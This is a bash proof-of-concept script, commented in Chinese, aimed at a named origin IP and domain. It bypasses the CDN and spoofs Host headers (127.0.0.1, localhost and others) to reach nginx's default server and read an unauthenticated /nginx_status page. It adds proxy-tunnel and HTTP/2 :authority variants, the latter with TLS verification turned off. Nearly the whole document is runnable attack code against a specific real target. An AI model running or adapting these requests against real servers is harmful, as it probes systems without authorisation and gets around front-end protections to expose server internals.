#!/usr/bin/env bash
# 直连源站（不经 CDN）：改 Host 头落到 default_server -> 未鉴权读 /nginx_status
# 关键：Host 必须原样到达源站，普通 HTTP 代理会按 Host 分流/改写，需 --proxytunnel

TARGET_IP="104.143.46.101"
PORT="80"
BIZ_HOST="s555a.com"            # 业务 vhost 域名（对照用）
PROXY="http://127.0.0.1:21104"  # 平台出口代理；有直连条件时留空
CURL="curl -sS -i --max-time 10"

echo "=== [0] 基线：业务 vhost（证明 Host 路由生效）==="
$CURL -H "Host: ${BIZ_HOST}" "http://${TARGET_IP}:${PORT}/" | head -6
# 期望：HTTP/1.1 200 OK，正文为业务页（示例 Content-Length: 1041，<title>在线搜索</title>）

echo "=== [1] Host: 127.0.0.1 → 落入 default_server ==="
$CURL -H "Host: 127.0.0.1" "http://${TARGET_IP}:${PORT}/" | head -8
# 期望：200 + nginx 自带 404 静态页（示例 ETag "6a144ec1-8a"、Content-Length: 138、Last-Modified 2026-05-25）
# 若返回宝塔「没有找到站点」页 → 同一手法，只是默认站是宝塔

echo "=== [2] 核心：默认站上的 stub_status ==="
$CURL -H "Host: 127.0.0.1" "http://${TARGET_IP}:${PORT}/nginx_status"
# 期望：200 + Content-Type: text/plain，正文形如
#   Active connections: 2
#   server accepts handled requests
#    354441 354441 1395001
#   Reading: 0 Writing: 1 Waiting: 1

echo "=== [3] 对照：同一路径在业务 vhost 下不存在 ==="
$CURL -H "Host: ${BIZ_HOST}" "http://${TARGET_IP}:${PORT}/nginx_status" | head -5
# 期望：404（示例 548B）→ 坐实 200 是 Host/vhost 造成的

echo "=== [4] 实时性复核：计数应递增 ==="
sleep 2
$CURL -H "Host: 127.0.0.1" "http://${TARGET_IP}:${PORT}/nginx_status"
# 期望：accepts/handled/requests 比 [2] 大（示例 354442 354442 1395002）→ 实时计数器

# ---- Host 变体（任选其一，等价于 127.0.0.1）----
# for h in localhost 10.0.0.1 no-such-vhost.invalid; do
#   echo "--- $h"; $CURL -H "Host: $h" "http://${TARGET_IP}:${PORT}/nginx_status"
# done

# ---- 经代理时必须用 CONNECT 隧道，否则 Host 被代理规范化，打不到默认站 ----
# curl -sS -i --proxytunnel -x "${PROXY}" -H "Host: 127.0.0.1" "http://${TARGET_IP}/nginx_status"

# ---- HTTP/2 变体：:authority 与 Host 等价（SNI 固定业务域名）----
# const http2=require('http2'),tls=require('tls');
# const c=http2.connect('https://'+BIZ_HOST+':443',{createConnection:()=>tls.connect({host:EDGE,servername:BIZ_HOST,ALPNProtocols:['h2'],rejectUnauthorized:false})});
# const r=c.request({':authority':'127.0.0.1',':path':'/nginx_status',':method':'GET'}); r.end();

# ---- 已证否 / 边界（省额度）----
# - 默认站通常只有 GET/HEAD，其它方法 405
# - 默认站无 PHP/动态文件，不由此通向命令执行
# - /nginx_status 是计数页，不含路径/上游/版本明细
exit 0
